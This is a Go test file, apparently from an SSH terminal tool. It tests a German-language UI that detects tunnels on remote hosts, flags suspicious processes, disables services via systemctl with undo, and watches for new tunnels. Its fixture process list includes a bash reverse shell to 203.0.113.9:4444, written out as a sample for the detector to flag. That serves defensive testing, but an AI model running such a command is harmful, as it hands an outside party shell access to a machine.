package ui

import (
	"context"
	"strings"
	"testing"
	"time"

	"github.com/db9979/sshtermy/internal/domain"
	"github.com/db9979/sshtermy/internal/sshx"
	"github.com/db9979/sshtermy/internal/tunnels"
)

const tunTestOut = `root=1
p=101|1|root|86400|/usr/bin/cloudflared tunnel run web
p=102|1|root|600|/usr/local/bin/sshtermy anker start
p=103|1|www-data|30|bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1
cg=101|0::/system.slice/cloudflared.service
cg=102|0::/system.slice/sshtermy-anker.service
unit=cloudflared.service|enabled|/etc/systemd/system/cloudflared.service|on-failure
unit=sshtermy-anker.service|enabled|/etc/systemd/system/sshtermy-anker.service|always
anchor=/etc/sshtermy-anker/anker.json|https://relay.example.de|
`

// Lesen → Ampel → bestätigen → abschalten (zweimal j) → zurücknehmen.
func TestTunnelFlow(t *testing.T) {
	a := vulnTestApp(t)
	c, err := a.st.UpsertConnection(domain.Connection{Alias: "web01", Host: "10.0.0.5", Username: "admin", Group: "Prod"})
	if err != nil {
		t.Fatal(err)
	}
	rel, err := a.st.UpsertRelay(domain.Relay{Name: "Büro", Kind: "sshtermy", Base: "https://relay.example.de"})
	if err != nil {
		t.Fatal(err)
	}
	var ran []string
	out := tunTestOut
	old := tunExec
	defer func() { tunExec = old }()
	tunExec = func(*App, domain.Connection, bool) func(context.Context, string, bool) (sshx.RunResult, bool, error) {
		return func(_ context.Context, script string, _ bool) (sshx.RunResult, bool, error) {
			if strings.Contains(script, tunnels.Marker) {
				return sshx.RunResult{Output: []byte(out)}, true, nil
			}
			ran = append(ran, script)
			return sshx.RunResult{}, true, nil
		}
	}
	a.openTunnelsFolder()
	a.pickerChoose(pickItem{value: "Prod"})
	pumpEvents(t, a, func() bool { return !a.tun.busy && a.pick != nil })
	var labels []string
	for _, it := range a.pick.items {
		labels = append(labels, it.label+" | "+it.hint)
	}
	txt := strings.Join(labels, "\n")
	// verdächtig oben, eigener Vermittler grün
	if !strings.HasPrefix(labels[1], "▲") || !strings.Contains(txt, "✓ web01") || !strings.Contains(txt, "× web01") {
		t.Fatalf("Liste:\n%s", txt)
	}
	cf := ""
	for _, it := range a.pick.items {
		if strings.Contains(it.label, "cloudflared") {
			cf = it.value
		}
	}
	// Karte
	a.pickerChoose(a.pick.items[0])
	if a.modal == nil || !strings.Contains(strings.Join(a.modal.lines, "\n"), "Büro") {
		t.Fatalf("Karte: %+v", a.modal)
	}
	a.tunKey("left")
	// Einzelheiten → bestätigen
	for _, it := range a.pick.items {
		if it.value == cf {
			a.pickerChoose(it)
		}
	}
	if a.modal == nil || !a.modal.tun {
		t.Fatal("keine Einzelheiten")
	}
	a.tunKey("o")
	if a.modal.kind != mInput {
		t.Fatal("keine Eingabe für den Grund")
	}
	a.modal.in.SetValue("Webseite über Cloudflare")
	a.modal.onText(a.modal.in.Value())
	cc, _ := a.st.Connection(c.ID)
	if len(cc.Facts) != 1 {
		t.Fatalf("Bestätigung nicht gespeichert: %v", cc.Facts)
	}
	_, r, _ := a.tunFind(a.tun.curConn, a.tun.curID)
	if r.Level != tunnels.Confirmed {
		t.Fatalf("nicht bestätigt: %+v", r)
	}
	// abschalten: Stufe „deaktivieren“, zweimal j
	a.tunKey("x")
	if a.pick == nil {
		t.Fatal("keine Stufenwahl")
	}
	a.pickerChoose(a.pick.items[1])
	if a.modal == nil || !a.modal.twice || !strings.Contains(a.modal.body, "systemctl disable --now 'cloudflared.service'") {
		t.Fatalf("Rückfrage: %+v", a.modal)
	}
	cmd := a.modal.onYes()
	msg := cmd()
	a.Update(msg)
	if len(ran) != 1 || !strings.Contains(ran[0], "disable --now") {
		t.Fatalf("lief: %q", ran)
	}
	us := a.tunUndos(c.ID)
	if len(us) != 1 || !strings.Contains(us[0].Action.UndoScript(), "enable --now") {
		t.Fatalf("Rückweg: %+v", us)
	}
	pumpEvents(t, a, func() bool { return !a.tun.busy })
	// zurücknehmen
	a.askTunnelUndo(c.ID)
	a.pickerChoose(a.pick.items[0])
	a.Update(a.modal.onYes()())
	if len(ran) != 2 || !strings.Contains(ran[1], "enable --now") || len(a.tunUndos(c.ID)) != 0 {
		t.Fatalf("zurück: %q %+v", ran, a.tunUndos(c.ID))
	}
	// über den Vermittler verbunden: Anker nicht abschaltbar
	cc, _ = a.st.Connection(c.ID)
	cc.RelayID = rel.ID
	_, _ = a.st.UpsertConnection(cc)
	a.tun.hosts[0].conn = cc
	for _, r := range a.tunRated(a.tun.hosts[0]) {
		if r.Tool == "sshTermy-Anker" {
			a.askTunnelOff(a.tun.hosts[0], r)
			if a.pick != nil && strings.HasPrefix(a.pick.title, "Abschalten") {
				t.Fatal("eigene Leitung abschaltbar")
			}
		}
	}
}

// Tunnel-Wache meldet nur neue unbekannte Tunnel.
func TestTunnelWatch(t *testing.T) {
	a := vulnTestApp(t)
	c, _ := a.st.UpsertConnection(domain.Connection{Alias: "db01", Host: "10.0.0.6", Username: "root"})
	_ = a.st.UpdateSettings(func(s *domain.Settings) { s.TunnelWatch = 1 })
	out := "root=1\np=101|1|root|50|/usr/bin/cloudflared tunnel run x\n"
	old := tunExec
	defer func() { tunExec = old }()
	tunExec = func(*App, domain.Connection, bool) func(context.Context, string, bool) (sshx.RunResult, bool, error) {
		return func(context.Context, string, bool) (sshx.RunResult, bool, error) {
			return sshx.RunResult{Output: []byte(out)}, true, nil
		}
	}
	now := time.Now()
	a.tunWatchTick(now)
	a.tunWatchTick(now.Add(2 * time.Minute)) // erster Lauf nach einer Minute
	pumpEvents(t, a, func() bool { return a.storedTunnels(c.ID) != nil && len(a.tun.watchBusy) == 0 })
	if !tunToast(a, "cloudflared") {
		t.Fatal("neuer Tunnel nicht gemeldet")
	}
	a.toasts = nil
	a.tunWatchTick(now.Add(20 * time.Minute))
	pumpEvents(t, a, func() bool { return len(a.tun.watchBusy) == 0 })
	if tunToast(a, "cloudflared") {
		t.Fatal("bekannter Tunnel noch einmal gemeldet")
	}
}

func tunToast(a *App, sub string) bool {
	for _, x := range a.toasts {
		if strings.Contains(x.text, sub) {
			return true
		}
	}
	return false
}
